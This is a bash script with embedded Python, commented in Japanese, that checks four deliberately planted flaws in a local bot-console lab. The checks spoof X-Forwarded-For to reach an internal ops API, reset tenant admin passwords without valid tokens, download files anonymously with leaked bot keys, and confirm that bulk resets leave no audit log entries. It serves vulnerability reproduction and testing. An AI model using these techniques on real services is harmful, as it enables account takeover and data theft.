#!/usr/bin/env bash
# main（脆弱性のある構成）で4つの層の欠陥が成り立つことを確かめる。
# 送り先は 127.0.0.1 のこのラボだけ（リダイレクトは追わず、環境変数のプロキシも使わない）。
# 起動した直後（./scripts/lab.sh up の直後）の状態を前提にする。もう一度流すときは ./scripts/lab.sh down してから up する。
# 検査する Compose プロジェクトは、このコピー専用の名前（scripts/lab-env.sh）。そのコンテナが別のディレクトリから
# 作られていたら、何もせずに止める。
# 1件でも期待と違えば終了コード 1 で止まる。
set -euo pipefail

# shellcheck source=scripts/lab-env.sh
source "$(dirname "$0")/lab-env.sh"
cd "$LAB_ROOT"
PORT="${LAB_PORT:-20440}"
OPS_PORT="${LAB_OPS_PORT:-20441}"
PROJ="$LAB_PROJECT"
export PORT OPS_PORT PROJ
echo "=== compose project: ${PROJ} (${LAB_ROOT}) ==="
if ! lab_require_running gateway api db; then
  exit 1
fi

echo "=== [0] Waiting for http://127.0.0.1:${PORT}/ready and :${OPS_PORT}/ready (up to 60s) ==="
ready_ok=0
for _ in $(seq 1 60); do
  a="$(curl -fsS -m 2 --noproxy '*' "http://127.0.0.1:${PORT}/ready" 2>/dev/null || true)"
  b="$(curl -fsS -m 2 --noproxy '*' "http://127.0.0.1:${OPS_PORT}/ready" 2>/dev/null || true)"
  if printf '%s\n%s\n' "$a" "$b" | python3 -c '
import json, sys
lines = sys.stdin.read().splitlines()
try:
    ds = [json.loads(x) for x in lines[:2]]
except ValueError:
    sys.exit(1)
ok = all(isinstance(d, dict) and d.get("service") == "jusnity-bot-console-lab" and d.get("bots_seeded") == 8 for d in ds)
sys.exit(0 if ok else 1)
'; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-bot-console-lab did not become ready on 127.0.0.1:${PORT} and :${OPS_PORT}" >&2
  exit 1
fi

# 同じポートに別のプロジェクトがいないか（このプロジェクトの gateway が 127.0.0.1 の2つの口を出しているか）
pub="$(docker compose -p "$PROJ" port gateway 8080 2>/dev/null || true)"
ops="$(docker compose -p "$PROJ" port gateway 8081 2>/dev/null || true)"
if [[ "$pub" != "127.0.0.1:${PORT}" || "$ops" != "127.0.0.1:${OPS_PORT}" ]]; then
  echo "ERROR: compose project ${PROJ} does not publish gateway on 127.0.0.1:${PORT} / :${OPS_PORT} (got '${pub}' / '${ops}')" >&2
  exit 1
fi

python3 -u - <<'PY'
import http.client, json, os, subprocess, sys

PORT = int(os.environ["PORT"])
OPS_PORT = int(os.environ["OPS_PORT"])
PROJ = os.environ["PROJ"]

SEED_KEYS = {
    1: "bk-45562b0269ca871d", 2: "bk-c7c47194e625c56e", 3: "bk-4e2d8af491f5df4e", 4: "bk-ce96829eaa0ba20c",
    5: "bk-37d9d07aa7e46ddf", 6: "bk-d5d62c726d8f4ced", 7: "bk-67b43c6cf4c51f08", 8: "bk-d3615729e58a553f",
}
OPEN_BOTS = [1, 3, 4, 6, 8]
RESTRICTED_BOTS = [2, 5, 7]
OPEN_FILES = {1: [101], 3: [103, 104], 4: [105], 6: [107], 8: [109]}


def fail(msg):
    print("FAIL: " + msg, file=sys.stderr)
    sys.exit(1)


def call(port, method, path, headers=None, body=None):
    """127.0.0.1 だけへ送る。接続の失敗やタイムアウトは「成立」と数えずに止める。"""
    data = None if body is None else json.dumps(body).encode("utf-8")
    h = dict(headers or {})
    if body is not None:
        h["Content-Type"] = "application/json"
    try:
        conn = http.client.HTTPConnection("127.0.0.1", port, timeout=10)
        conn.request(method, path, body=data, headers=h)
        r = conn.getresponse()
        status, raw = r.status, r.read()
        conn.close()
    except Exception as e:
        fail("%s %s:%s: request error %s: %s" % (method, port, path, type(e).__name__, e))
    text = raw.decode("utf-8", "replace")
    try:
        obj = json.loads(text)
    except ValueError:
        obj = None
    return status, obj, text


def psql_int(sql):
    p = subprocess.run(
        ["docker", "compose", "-p", PROJ, "exec", "-T", "db", "psql", "-U", "postgres", "-d", "lab_botdesk", "-t", "-A", "-c", sql],
        capture_output=True, text=True, timeout=60,
    )
    out = p.stdout.strip()
    if p.returncode != 0 or not out.isdigit():
        fail("psql failed (rc=%s): %s %s" % (p.returncode, out, p.stderr.strip()[:300]))
    return int(out)


def login(tenant_id, password=None):
    pw = password if password is not None else "DemoAdmin-%02d!" % tenant_id
    st, _, _ = call(PORT, "POST", "/admin/api/login", body={"email": "admin%02d@example.com" % tenant_id, "password": pw})
    return st


RESET_TENANTS = list(range(3, 15))  # 層2で13・14、層4で3〜12をリセットする

# 起動した直後の状態か（前の実行でリセット済みのパスワードを、今回のリセットの成功と数えない）
not_fresh = [t for t in RESET_TENANTS if login(t) != 200]
if not_fresh:
    fail("tenant admins %s cannot log in before the test (already reset by an earlier run?). "
         "Run './scripts/lab.sh down' and './scripts/lab.sh up' first." % not_fresh)
audit_before = psql_int("SELECT count(*) FROM ops_audit_log")
SPOOF = "10.44.0.10"

print("=== [1] Layer 1 (entry restriction): the public entry trusts a client-supplied X-Forwarded-For ===")
leaked = set()
for xff in (SPOOF, SPOOF + ", 203.0.113.9"):
    st, obj, text = call(PORT, "GET", "/ops/api/bots", headers={"X-Forwarded-For": xff})
    if st != 200 or not isinstance(obj, dict) or obj.get("count") != 8:
        fail("expected spoofed X-Forwarded-For '%s' to reach the ops API on main, got %s %s" % (xff, st, text[:200]))
    leaked |= {b.get("bot_key") for b in obj.get("bots", []) if isinstance(b, dict)}
if leaked != set(SEED_KEYS.values()):
    fail("expected all 8 bot keys to be listed, got %s" % sorted(leaked))
# 対照：偽の送り元を付けなければ、公開の入口からは断られる（制限そのものはある）
st, obj, _ = call(PORT, "GET", "/ops/api/bots")
if st != 403 or not isinstance(obj, dict) or obj.get("detail") != "ops_network_only":
    fail("expected the public entry without spoofing to be refused with 403 ops_network_only, got %s %s" % (st, obj))
print("REPRODUCED Layer 1: public entry + 'X-Forwarded-For: %s' reached /ops/api/bots and listed all %d bot keys." % (SPOOF, len(leaked)))

print("=== [2] Layer 2 (function-level authorization): ops API functions do not check the operator ===")
st, obj, _ = call(OPS_PORT, "GET", "/ops/api/me")
if st != 401:
    fail("expected /ops/api/me without a token to be 401 (the only checked endpoint), got %s %s" % (st, obj))
st, obj, _ = call(OPS_PORT, "GET", "/ops/api/bots")
if st != 200 or not isinstance(obj, dict) or obj.get("count") != 8:
    fail("expected /ops/api/bots without any token to succeed on main, got %s %s" % (st, obj))
cases = [
    (13, {"Authorization": "Bearer demo-ops-viewer-c"}, "viewer role"),
    (14, {"Authorization": "Bearer not-a-real-token"}, "invalid token"),
]
for tenant, hdr, label in cases:
    if login(tenant) != 200:
        fail("tenant %d admin should be able to log in with the old password right before the reset" % tenant)
    st, obj, _ = call(OPS_PORT, "POST", "/ops/api/tenants/%d/admin/password-reset" % tenant, headers=hdr)
    if st != 200 or not isinstance(obj, dict) or obj.get("status") != "reset":
        fail("expected password reset by %s to succeed on main, got %s %s" % (label, st, obj))
    if login(tenant) != 401:
        fail("expected tenant %d admin login to fail after the reset" % tenant)
print("REPRODUCED Layer 2: /ops/api/bots answered without a token; a viewer token and an invalid token both reset admin passwords (tenants 13, 14: login 200 before, 401 after).")

print("=== [3] Layer 3 (registered files): anyone with a bot key can download files of bots without access restriction ===")
got_files = []
for bot in OPEN_BOTS:
    key = SEED_KEYS[bot]
    st, obj, _ = call(PORT, "POST", "/chat/%s/ask" % key, body={"question": "受付 保証 パスワード 経費 選考"})
    if st != 200 or not isinstance(obj, dict) or "【架空】" not in str(obj.get("answer", "")):
        fail("expected anonymous chat on open bot %d to answer, got %s %s" % (bot, st, obj))
    for fid in OPEN_FILES[bot]:
        st, obj, text = call(PORT, "GET", "/chat/%s/files/%d" % (key, fid))
        if st != 200 or ("FILE-%d" % fid) not in text:
            fail("expected anonymous download of file %d on open bot %d to succeed on main, got %s %s" % (fid, bot, st, text[:200]))
        got_files.append(fid)
for bot in RESTRICTED_BOTS:
    st, obj, _ = call(PORT, "POST", "/chat/%s/ask" % SEED_KEYS[bot], body={"question": "休暇"})
    if st != 401:
        fail("expected anonymous chat on restricted bot %d to be 401, got %s %s" % (bot, st, obj))
print("REPRODUCED Layer 3: anonymous answers from %d open bots and %d registered files downloaded %s; restricted bots answered 401." % (len(OPEN_BOTS), len(got_files), got_files))

print("=== [4] Layer 4 (detection): bulk resets are neither blocked nor recorded ===")
statuses = []
for tenant in range(3, 13):
    if login(tenant) != 200:
        fail("tenant %d admin should be able to log in with the old password right before the reset" % tenant)
    st, obj, _ = call(PORT, "POST", "/ops/api/tenants/%d/admin/password-reset" % tenant, headers={"X-Forwarded-For": SPOOF})
    statuses.append(st)
if statuses != [200] * 10:
    fail("expected 10 unauthenticated resets in a row to all succeed on main, got %s" % statuses)
still_ok = [t for t in range(3, 13) if login(t) != 401]
if still_ok:
    fail("expected reset admins to be unable to log in, but tenants %s still can" % still_ok)
# 取得した BOT の識別子だけでは管理者として入れない（公表された「ログインできない仕組み」に合わせた作り）
for key in list(SEED_KEYS.values())[:3]:
    if login(1, password=key) != 401:
        fail("expected login with a bot key as password to fail")
audit_after = psql_int("SELECT count(*) FROM ops_audit_log")
if audit_after != audit_before:
    fail("expected no new ops audit rows on main (before=%d after=%d)" % (audit_before, audit_after))
print("REPRODUCED Layer 4: 10 resets in a row (tenants 3-12, each login 200 before and 401 after) all returned 200 with no block, and ops_audit_log gained 0 rows (before=%d after=%d)." % (audit_before, audit_after))
print("NOTE: logging in with a leaked bot key as the password still fails (401).")
PY

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
